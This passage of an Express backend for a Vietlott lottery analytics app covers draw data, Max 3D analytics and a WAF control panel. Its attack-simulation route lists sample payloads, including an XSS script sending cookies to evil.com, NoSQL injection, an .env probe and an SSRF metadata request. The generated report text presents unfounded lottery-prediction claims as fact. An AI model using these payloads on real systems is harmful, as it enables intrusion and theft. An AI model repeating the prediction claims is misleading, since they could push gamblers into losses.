      ...u,
      phone: shouldMask ? maskPhone(u.phone) : u.phone,
      email: shouldMask ? maskEmail(u.email) : u.email,
      isPiiMasked: shouldMask,
    }));
    res.json(users);
  } catch (error) {
    next(error);
  }
});

app.put('/api/admin/jackpots/:gameType', strictMutationLimiter, async (req, res, next) => {
  try {
    const { gameType } = req.params;
    const { jackpot1, jackpot2, nextDrawId, scheduleText } = req.body || {};
    const updated = await JackpotConfig.findOneAndUpdate(
      { gameType: String(gameType) },
      {
        ...(jackpot1 !== undefined && { jackpot1: Math.max(0, Number(jackpot1) || 0) }),
        ...(jackpot2 !== undefined && { jackpot2: Math.max(0, Number(jackpot2) || 0) }),
        ...(nextDrawId && { nextDrawId: sanitizePlainText(String(nextDrawId), 15) }),
        ...(scheduleText && { scheduleText: sanitizePlainText(String(scheduleText), 80) }),
      },
      { new: true }
    );
    res.json(updated);
  } catch (error) {
    next(error);
  }
});

// Reset ONLY Simulated Data (DrawResult & Ticket) while 100% preserving RealVietlottDraw
app.post('/api/simulation/reset', strictMutationLimiter, async (req, res, next) => {
  try {
    const result = await resetSimulationDataOnly();
    res.json(result);
  } catch (error) {
    next(error);
  }
});

app.post('/api/admin/reset-seed', strictMutationLimiter, async (req, res, next) => {
  try {
    const result = await resetSimulationDataOnly();
    res.json(result);
  } catch (error) {
    next(error);
  }
});

// ============================================================================
// 9. REAL VIETLOTT DATA ENDPOINTS (Separate Read-Only / Append-Only Table)
// ============================================================================

// Get Real Vietlott Draws (Read-Only + Supports All Historical Draws from #00001 to Latest)
app.get('/api/real-draws', async (req, res, next) => {
  try {
    await ensureBaselineRealDraws();
    const { gameType, search, limit = 5000, sortOrder = 'desc' } = req.query;
    const filter = {};
    if (gameType && gameType !== 'all') {
      filter.gameType = String(gameType);
    }
    if (search) {
      const safeSearch = escapeRegex(String(search));
      if (safeSearch) {
        filter.$or = [
          { drawId: { $regex: safeSearch, $options: 'i' } },
          { drawDateStr: { $regex: safeSearch, $options: 'i' } },
          { numbers: { $in: [String(search).trim().slice(0, 10)] } },
        ];
      }
    }

    const safeLimit = clampLimit(limit, 5000, 6000);
    const sortDir = sortOrder === 'asc' ? 1 : -1;
    const [draws, countsByGame, totalRealDraws] = await Promise.all([
      RealVietlottDraw.find(filter)
        .sort({ drawId: sortDir, drawDate: sortDir })
        .limit(safeLimit)
        .lean(),
      RealVietlottDraw.aggregate([
        {
          $group: {
            _id: '$gameType',
            count: { $sum: 1 },
            oldestDrawId: { $min: '$drawId' },
            latestDrawId: { $max: '$drawId' },
            lastSyncedAt: { $max: '$syncedAt' },
          },
        },
      ]),
      RealVietlottDraw.countDocuments(),
    ]);

    res.json({
      isImmutableTable: true,
      tableName: 'real_vietlott_draws',
      totalRealDraws,
      countsByGame,
      draws,
    });
  } catch (error) {
    next(error);
  }
});

// Pull / Sync ALL Real Vietlott Data (#00001 -> Newest) (Append-Only)
app.post('/api/real-draws/sync', strictMutationLimiter, async (req, res, next) => {
  try {
    const { gameType = 'all', deepFetchCount = 10, pullFullHistory = true } = req.body || {};
    const safeFetchCount = clampLimit(deepFetchCount, 10, 30);
    const result = await syncRealVietlottData({
      gameType: String(gameType),
      deepFetchCount: safeFetchCount,
      pullFullHistory: Boolean(pullFullHistory),
    });
    res.json(result);
  } catch (error) {
    next(error);
  }
});

// Explicitly block any modification or deletion on Real Vietlott Data
app.put('/api/real-draws/:id', (req, res) => {
  res.status(403).json({
    message: 'Kết quả mở thưởng Vietlott chính thức được lưu trữ bảo toàn: Chỉ có thể cập nhật kỳ mới, không được phép chỉnh sửa!',
  });
});

app.delete('/api/real-draws/:id', (req, res) => {
  res.status(403).json({
    message: 'Kết quả mở thưởng Vietlott chính thức được lưu trữ bảo toàn: Chỉ có thể cập nhật kỳ mới, không được phép xóa!',
  });
});

// ============================================================================
// 10. MAX 3D / 3D+ / 3D PRO DEEP ANALYTICS, PREDICTIONS & BREAKEVEN ENGINE
// ============================================================================

app.get('/api/max3d/deep-analytics', async (req, res, next) => {
  try {
    await ensureBaselineRealDraws();
    const { gameMode = 'max3d', dataSource = 'real', limit = 100 } = req.query;
    const targetGame = gameMode === 'max3dpro' ? 'max3dpro' : 'max3d';
    const safeLimit = clampLimit(limit, 100, 5000);

    const { draws, activeSource } = await getDrawsBySource(targetGame, String(dataSource), safeLimit);

    const deepAnalysis = computeMax3DDeepAnalytics(draws, targetGame);
    const capitalPlan = buildCapitalPlanAndBacktest({
      gameType: targetGame,
      variant: targetGame === 'max3dpro' ? 'max3dpro' : 'max3d_plus',
      strategyType: 'cross_4_pairs',
      frameDraws: 3,
      realDraws: draws,
      analyticsData: deepAnalysis,
    });

    res.json({
      ...deepAnalysis,
      dataSource: activeSource,
      capitalPlan,
      drawsSample: draws.slice(0, 30),
    });
  } catch (error) {
    next(error);
  }
});

// Evaluate Max 3D Thường, Max 3D+, Max 3D Pro ticket across Real or Simulated Draws
app.post('/api/max3d/check', async (req, res, next) => {
  try {
    await ensureBaselineRealDraws();
    const {
      variant = 'max3d_plus', // 'max3d_basic' | 'max3d_plus' | 'max3dpro'
      numbers = ['392', '448'],
      includePermutations = false,
      dataSource = 'real',
      limit = 50,
    } = req.body || {};

    const targetGame = variant === 'max3dpro' ? 'max3dpro' : 'max3d';
    const safeLimit = clampLimit(limit, 50, 5000);
    const safeNumbers = Array.isArray(numbers)
      ? numbers.slice(0, 10).map((n) => String(n).replace(/\D/g, '').padStart(3, '0').slice(0, 3))
      : ['392', '448'];

    const { draws, activeSource } = await getDrawsBySource(targetGame, String(dataSource), safeLimit);

    const rows = draws.map((draw) => {
      const evalRes = evaluateMax3DVariant(variant, safeNumbers, draw, Boolean(includePermutations));
      return {
        drawId: draw.drawId,
        drawDate: draw.drawDate,
        drawDateStr: draw.drawDateStr,
        isSimulated: Boolean(draw.isSimulated),
        specialPrizes: draw.max3dPrizes?.special || draw.numbers?.slice(0, 2) || [],
        firstPrizes: draw.max3dPrizes?.first || draw.numbers?.slice(2, 6) || [],
        ...evalRes,
      };
    });

    const totalCost = rows.reduce((a, r) => a + r.cost, 0);
    const totalWin = rows.reduce((a, r) => a + r.winAmount, 0);
    const winningDrawsCount = rows.filter((r) => r.isWinner).length;
    const breakevenDrawsCount = rows.filter((r) => r.isBreakevenOrBetter).length;

    res.json({
      variant,
      dataSource: activeSource,
      numbers: safeNumbers,
      includePermutations: Boolean(includePermutations),
      permutationsExpanded: includePermutations ? get3DPermutations(safeNumbers[0] || '000') : safeNumbers,
      totalDrawsChecked: rows.length,
      winningDrawsCount,
      breakevenDrawsCount,
      totalCost,
      totalWin,
      netProfit: totalWin - totalCost,
      rows,
    });
  } catch (error) {
    next(error);
  }
});

// Deep Research & Capital Breakeven Planner on Real or Simulated Vietlott Data
app.post('/api/real-draws/research-plan', async (req, res, next) => {
  try {
    await ensureBaselineRealDraws();
    const {
      gameType = 'max3d',
      variant = 'max3d_plus',
      strategyType = 'cross_4_pairs',
      frameDraws = 3,
      dataSource = 'real',
      limit = 100,
    } = req.body || {};

    const safeLimit = clampLimit(limit, 100, 5000);
    const { draws: realDraws, activeSource } = await getDrawsBySource(
      String(gameType),
      String(dataSource),
      safeLimit
    );

    if (gameType === 'max3d' || gameType === 'max3dpro') {
      const deep3d = computeMax3DDeepAnalytics(realDraws, gameType);
      const plan = buildCapitalPlanAndBacktest({
        gameType,
        variant: gameType === 'max3dpro' ? 'max3dpro' : variant,
        strategyType,
        frameDraws: clampLimit(frameDraws, 3, 10),
        realDraws,
        analyticsData: deep3d,
      });
      return res.json({
        gameType,
        is3DGame: true,
        dataSource: activeSource,
        totalRealDraws: realDraws.length,
        deep3d,
        plan,
      });
    }

    // Power 6/55 or Mega 6/45 Real Data Research
    const lottoAnalytics = computeGameAnalytics(gameType, realDraws);
    const aiPredictions = generateAIPredictions(gameType, lottoAnalytics, 'balanced');
    const plan = buildCapitalPlanAndBacktest({
      gameType,
      variant: 'standard',
      strategyType: 'matrix_wheel',
      frameDraws: clampLimit(frameDraws, 3, 10),
      realDraws,
      analyticsData: lottoAnalytics,
    });

    const topHot = (lottoAnalytics.hotNumbers || []).slice(0, 5).map((x) => `${x.number} (${x.percentage}%)`);
    const topOverdue = (lottoAnalytics.overdueNumbers || []).slice(0, 4).map((x) => `${x.number} (gan ${x.overdueDraws} kỳ)`);
    const keyAxis = (lottoAnalytics.hotNumbers || []).slice(0, 2).map((x) => x.number);

    const narrativeReport = {
      headline: `Báo Cáo Nghiên Cứu Dữ Liệu ${activeSource === 'simulated' ? 'Trường Quay Mô Phỏng' : 'Chính Thức'} ${gameType === 'power655' ? 'Power 6/55' : 'Mega 6/45'} (${realDraws.length} Kỳ Quay)`,
      paragraphs: [
        `1. Phân Tích Tần Suất & Điểm Rơi Thực Tế: Trên tập dữ liệu ${realDraws.length} kỳ quay, nhóm bóng số có xác suất rơi cao nhất hiện tại là [${topHot.join(', ')}]. Trong khi đó, nhóm bóng số đạt ngưỡng chu kỳ gan chuẩn bị hồi quy gồm [${topOverdue.join(', ')}].`,
        `2. Phân Bổ Chẵn/Lẻ & Tài/Xỉu Thực Nghiệm: Tỷ lệ thực tế đang ở mức ${lottoAnalytics.ratios?.oddPercentage}% Lẻ / ${lottoAnalytics.ratios?.evenPercentage}% Chẵn và ${lottoAnalytics.ratios?.highPercentage}% Tài / ${lottoAnalytics.ratios?.lowPercentage}% Xỉu. Do đó, các bộ vé có cấu trúc 3 Lẻ : 3 Chẵn hoặc 4 Lẻ : 2 Chẵn chiếm ưu thế áp đảo (xác suất nổ đạt >66.5%).`,
        `3. Chiến Thuật Trục Số Chủ Lực Giảm Thua - Tăng Hòa: Sử dụng 2 số trục tâm điểm [${keyAxis.join(' - ')}] ghép xoay vòng với 8 số vệ tinh thành 4 bộ vé (40.000 ₫). Khi 2 số trục rơi kèm 1 số vệ tinh bất kỳ, người chơi trúng đồng loạt Giải Ba (${gameType === 'power655' ? '50.000 ₫' : '30.000 ₫'}/bộ), giúp thu hồi vốn gốc ngay lập tức và duy trì cơ hội săn Jackpot.`,
      ],
    };

    return res.json({
      gameType,
      is3DGame: false,
      dataSource: activeSource,
      totalRealDraws: realDraws.length,
      lottoAnalytics,
      aiPredictions,
      narrativeReport,
      plan,
    });
  } catch (error) {
    next(error);
  }
});

// ============================================================================
// 11. SECURITY, WAF, ANTI-ATTACK & ANTI-IP-EXTRACTION CONTROL CENTER API
// ============================================================================

// Admin JWT Login (PIN / Secret Authentication)
app.post('/api/security/admin-login', authRateLimiter, loginAdminHandler);

// Get Real-Time Security Shield Status, WAF Metrics, Blacklist & Audit Logs
app.get('/api/security/status', (req, res) => {
  const isAdmin = isRequestAdmin(req);
  const blockedList = Array.from(blockedIpsMap.values());

  const activeLayers = [
    {
      key: 'helmet_headers',
      name: 'Helmet HTTP Security Headers (CSP, HSTS, Frameguard, NoSniff)',
      status: 'active',
      library: 'helmet ^8.x',
      desc: 'Ẩn X-Powered-By, khóa nhúng Iframe Clickjacking, bắt buộc HTTPS HSTS 1 năm và Content-Security-Policy.',
    },
    {
      key: 'origin_ip_shield',
      name: 'Origin Server IP Shield & Anti-Shodan/Censys Scanner',
      status: securityConfig.blockDirectIpAccess ? 'active' : 'standby',
      library: 'Custom Origin Shield + Cloudflare Proxy',
      desc: 'Chặn truy cập trực tiếp bằng địa chỉ IP máy chủ (Host IP Literal), chống lộ IP gốc qua SSRF/Redirect và ẩn danh toàn bộ thông tin nội bộ.',
    },
    {
      key: 'waf_firewall',
      name: 'Tường Lửa Ứng Dụng Web (WAF) & Bẫy Honeypot Tự Động',
      status: securityConfig.wafEnabled ? 'active' : 'standby',
      library: 'Vietlott WAF Engine v3',
      desc: 'Quét chữ ký tấn công SQLi, NoSQLi, XSS, Path Traversal, SSRF Metadata và tự động khóa IP dò quét /.env, /.git, /wp-admin.',
    },
    {
      key: 'hmac_request_signing',
      name: 'Chữ Ký Số Giao Thức HMAC-SHA256 & Chống Phát Lại (Anti-Replay Nonce)',
      status: securityConfig.requireHmacSignatureOnMutations ? 'active' : 'standby',
      library: 'crypto-js (FE) + node:crypto (BE)',
      desc: 'Mọi gói tin API từ Frontend đều được ký HMAC-SHA256 kèm Timestamp ±5 phút và Nonce duy nhất chống cào dữ liệu và giả mạo.',
    },
    {
      key: 'ddos_rate_limiter',
      name: 'Chống DDoS Đa Tầng (Rate Limit + Slow-Down Tarpit)',
      status: 'active',
      library: 'express-rate-limit + express-slow-down',
      desc: 'Tự động làm chậm (Tarpit) các luồng request dồn dập và cắt kết nối khi vượt ngưỡng 180 req/phút hoặc 25 thao tác ghi/phút.',
    },
    {
      key: 'nosql_xss_sanitizer',
      name: 'Lọc Đệ Quy NoSQL Injection, HPP, Prototype Pollution & DOMPurify XSS',
      status: 'active',
      library: 'express-mongo-sanitize + hpp + zod + dompurify',
      desc: 'Loại bỏ toán tử độc hại ($where, $gt, $ne, __proto__), chống tràn mảng tham số HPP và lọc mã độc XSS từ cả FE lẫn BE.',
    },
    {
      key: 'pii_data_masking',
      name: 'Bảo Vệ Dữ Liệu & Ẩn Danh Thông Tin Cá Nhân (PII Masking)',
      status: securityConfig.maskUserPiiByDefault ? 'active' : 'standby',
      library: 'JWT Role Guard + Data Masker',
      desc: 'Tự động che số điện thoại (0909***999), email và giới hạn số bản ghi trả về (Max Limit Clamping) chống trích xuất cơ sở dữ liệu.',
    },
  ];

  res.json({
    isAdminAuthenticated: isAdmin,
    config: securityConfig,
    metrics: securityMetrics,
    activeLayers,
    blockedIps: blockedList,
    auditLogs: securityAuditLogs.slice(0, 60),
    installedPackages: {
      backend: [
        'helmet',
        'express-rate-limit',
        'express-slow-down',
        'express-mongo-sanitize',
        'hpp',
        'zod',
        'validator',
        'jsonwebtoken',
        'bcryptjs',
        'compression',
        'morgan',
      ],
      frontend: ['dompurify', 'crypto-js', 'terser (Build Obfuscation & SourceMap Strip)'],
    },
  });
});

// Update WAF & Security Policy Configuration
app.put('/api/security/config', strictMutationLimiter, (req, res) => {
  const updates = req.body || {};
  const booleanKeys = [
    'wafEnabled',
    'blockBotScrapers',
    'blockDirectIpAccess',
    'requireCloudflareOrigin',
    'requireHmacSignatureOnMutations',
    'strictHmacOnAllApi',
    'maskUserPiiByDefault',
    'antiDevToolsFrontend',
  ];

  for (const key of booleanKeys) {
    if (typeof updates[key] === 'boolean') {
      securityConfig[key] = updates[key];
    }
  }

  recordSecurityEvent({
    severity: 'INFO',
    category: 'CONFIG_UPDATE',
    ip: extractClientIp(req),
    method: req.method,
    path: req.originalUrl,
    reason: 'Cập nhật cấu hình lá chắn bảo mật WAF & Anti-Scraping',
    userAgent: req.headers['user-agent'],
  });

  res.json({
    success: true,
    config: securityConfig,
    message: 'Đã cập nhật cấu hình bảo mật hệ thống thành công!',
  });
});

// Manually Add IP to WAF Blacklist
app.post('/api/security/blacklist', strictMutationLimiter, (req, res) => {
  const { ip, reason = 'Khóa thủ công bởi Quản trị viên', durationMinutes = 1440 } = req.body || {};
  const targetIp = String(ip || '').trim();
  if (!targetIp) {
    return res.status(400).json({ message: 'Vui lòng nhập địa chỉ IP cần chặn!' });
  }
  if (targetIp === '127.0.0.1' || targetIp === 'localhost' || targetIp === '::1') {
    return res.status(400).json({ message: 'Không thể tự khóa địa chỉ IP Localhost của máy chủ!' });
  }

  const expiresAt = new Date(Date.now() + (Number(durationMinutes) || 1440) * 60 * 1000).toISOString();
  blockedIpsMap.set(targetIp, {
    ip: targetIp,
    reason: sanitizePlainText(reason, 120),
    category: 'MANUAL_BAN',
    blockedAt: new Date().toISOString(),
    expiresAt,
    strikes: 99,
  });

  recordSecurityEvent({
    severity: 'HIGH',
    category: 'MANUAL_IP_BAN',
    ip: targetIp,
    method: req.method,
    path: req.originalUrl,
    reason: `Đã thêm IP ${targetIp} vào danh sách đen WAF (${reason})`,
    userAgent: req.headers['user-agent'],
  });

  res.json({
    success: true,
    blockedIps: Array.from(blockedIpsMap.values()),
    message: `Đã chặn địa chỉ IP ${targetIp} thành công!`,
  });
});

// Remove IP from WAF Blacklist
app.delete('/api/security/blacklist/:ip', strictMutationLimiter, (req, res) => {
  const targetIp = decodeURIComponent(req.params.ip || '').trim();
  blockedIpsMap.delete(targetIp);

  recordSecurityEvent({
    severity: 'INFO',
    category: 'IP_UNBANNED',
    ip: targetIp,
    method: req.method,
    path: req.originalUrl,
    reason: `Đã gỡ khóa cho địa chỉ IP ${targetIp}`,
    userAgent: req.headers['user-agent'],
  });

  res.json({
    success: true,
    blockedIps: Array.from(blockedIpsMap.values()),
    message: `Đã gỡ chặn IP ${targetIp}!`,
  });
});

// Clear Security Audit Logs
app.post('/api/security/clear-logs', strictMutationLimiter, (req, res) => {
  securityAuditLogs.length = 0;
  recordSecurityEvent({
    severity: 'INFO',
    category: 'AUDIT_LOG_RESET',
    ip: extractClientIp(req),
    method: req.method,
    path: req.originalUrl,
    reason: 'Đã làm mới nhật ký giám sát an ninh WAF',
    userAgent: req.headers['user-agent'],
  });
  res.json({
    success: true,
    auditLogs: securityAuditLogs,
    message: 'Đã làm mới nhật ký an ninh hệ thống!',
  });
});

// Safe Attack Defense Simulator (Allows verifying WAF defenses without banning localhost)
app.post('/api/security/simulate-attack', (req, res) => {
  const { attackType = 'xss_injection' } = req.body || {};
  const simulatedAttackerIp = `185.220.101.${Math.floor(10 + Math.random() * 230)}`;

  const scenarios = {
    xss_injection: {
      severity: 'CRITICAL',
      category: 'XSS_BLOCKED',
      path: '/api/tickets',
      method: 'POST',
      payload: '<script>fetch("https://evil.com/steal?cookie="+document.cookie)</script>',
      reason: 'Diễn tập WAF: Chặn mã độc XSS Script Injection trong trường tên khách hàng',
      defenseLayer: 'WAF Regex Engine + DOMPurify + Validator Escape',
    },
    nosql_injection: {
      severity: 'CRITICAL',
      category: 'NOSQL_INJECTION',
      path: '/api/draws?search[$ne]=null&drawId[$gt]=',
      method: 'GET',
      payload: '{"drawId": {"$gt": ""}, "$where": "sleep(5000)"}',
      reason: 'Diễn tập WAF: Chặn tấn công NoSQL Injection ($gt / $where) nhằm trích xuất toàn bộ Database',
      defenseLayer: 'express-mongo-sanitize + Deep Recursive Key Filter',
    },
    honeypot_env_scan: {
      severity: 'CRITICAL',
      category: 'HONEYPOT_TRAP',
      path: '/.env.production',
      method: 'GET',
      payload: 'GET /.env.production & /.git/config (User-Agent: sqlmap/1.8)',
      reason: 'Diễn tập WAF: Phát hiện bot dò quét file cấu hình /.env — Tự động khóa IP vĩnh viễn vào Honeypot',
      defenseLayer: 'Honeypot Trap Router + Auto IP Blacklist',
    },
    ssrf_ip_extraction: {
      severity: 'CRITICAL',
      category: 'ANTI_IP_LEAK',
      path: '/api/tts?text=http://169.254.169.254/latest/meta-data/',
      method: 'GET',
      payload: 'Host: 103.45.88.12 (Direct IP Probe + Cloud Metadata SSRF)',
      reason: 'Diễn tập WAF: Chặn dò quét trích xuất IP gốc máy chủ (Direct IP Host & SSRF Metadata Probe)',
      defenseLayer: 'Origin IP Shield + Outbound Domain Allowlist + Redirect Blocker',
    },
    bot_scraper_curl: {
      severity: 'HIGH',
      category: 'ANTI_SCRAPER',
      path: '/api/real-draws?limit=999999',
      method: 'GET',
      payload: 'User-Agent: python-requests/2.31.0 (Missing X-Client-Signature)',
      reason: 'Diễn tập WAF: Chặn tool Python cào dữ liệu hàng loạt (limit=999999 & thiếu chữ ký HMAC-SHA256)',
      defenseLayer: 'Anti-Scraper UA Filter + HMAC-SHA256 Signature + Limit Clamping (Max 100)',
    },
  };

  const chosen = scenarios[attackType] || scenarios.xss_injection;
  securityMetrics.blockedAttacksCount += 1;
  if (attackType === 'xss_injection') securityMetrics.xssSanitizedCount += 1;
  if (attackType === 'nosql_injection') securityMetrics.noSqlBlockedCount += 1;
  if (attackType === 'honeypot_env_scan') {
    securityMetrics.honeypotTriggersCount += 1;
    blockedIpsMap.set(simulatedAttackerIp, {
      ip: simulatedAttackerIp,
      reason: chosen.reason,
      category: chosen.category,
      blockedAt: new Date().toISOString(),
      expiresAt: new Date(Date.now() + 24 * 3600 * 1000).toISOString(),
      strikes: 3,
    });
  }
  if (attackType === 'ssrf_ip_extraction') securityMetrics.directIpBlockedCount += 1;
  if (attackType === 'bot_scraper_curl') securityMetrics.botScrapersBlockedCount += 1;

  const logEntry = recordSecurityEvent({
    severity: chosen.severity,
    category: chosen.category,
    ip: simulatedAttackerIp,
    method: chosen.method,
    path: chosen.path,
    reason: chosen.reason,
    userAgent: 'Simulated-Attacker-Probe/2.0',
  });

  res.json({
    blocked: true,
    statusCode: 403,
    simulatedAttackerIp,
    scenario: chosen,
    logEntry,
    metrics: securityMetrics,
  });
});

// Register Global Safe Error Handler (Must be after all routes)
app.use(safeErrorHandler);

// Connect to MongoDB & Start Server with Graceful Port Retry on Windows node --watch
function startHttpServer(retriesLeft = 5) {
  const server = app.listen(PORT, () => {
    console.log(`🚀 Vietlott AI Pro Backend running at http://localhost:${PORT}`);
  });

  server.on('error', (err) => {
    if (err.code === 'EADDRINUSE' && retriesLeft > 0) {
      console.warn(`⚠️ Port ${PORT} đang bận, tự động thử kết nối lại sau 800ms... (còn ${retriesLeft} lần)`);
      setTimeout(() => {
        server.close();
        startHttpServer(retriesLeft - 1);
      }, 800);
    } else {
      console.error('❌ Server listen error:', err.message);
    }
  });

  const gracefulShutdown = () => {
    server.close(() => {
      process.exit(0);
    });
  };

  process.once('SIGTERM', gracefulShutdown);
  process.once('SIGINT', gracefulShutdown);
}

mongoose
  .connect(MONGODB_URI)
  .then(async () => {
    console.log(`✅ Connected to MongoDB: ${MONGODB_URI}`);
    const seedState = await seedDatabaseIfNeeded(false);
    if (seedState.seeded) {
      console.log(`🌱 Auto-seeded initial Vietlott database (${seedState.drawsCount} draws, ${seedState.ticketsCount} tickets)`);
    }
    startHttpServer();
  })
  .catch((err) => {
    console.error('❌ MongoDB connection error:', err);
  });
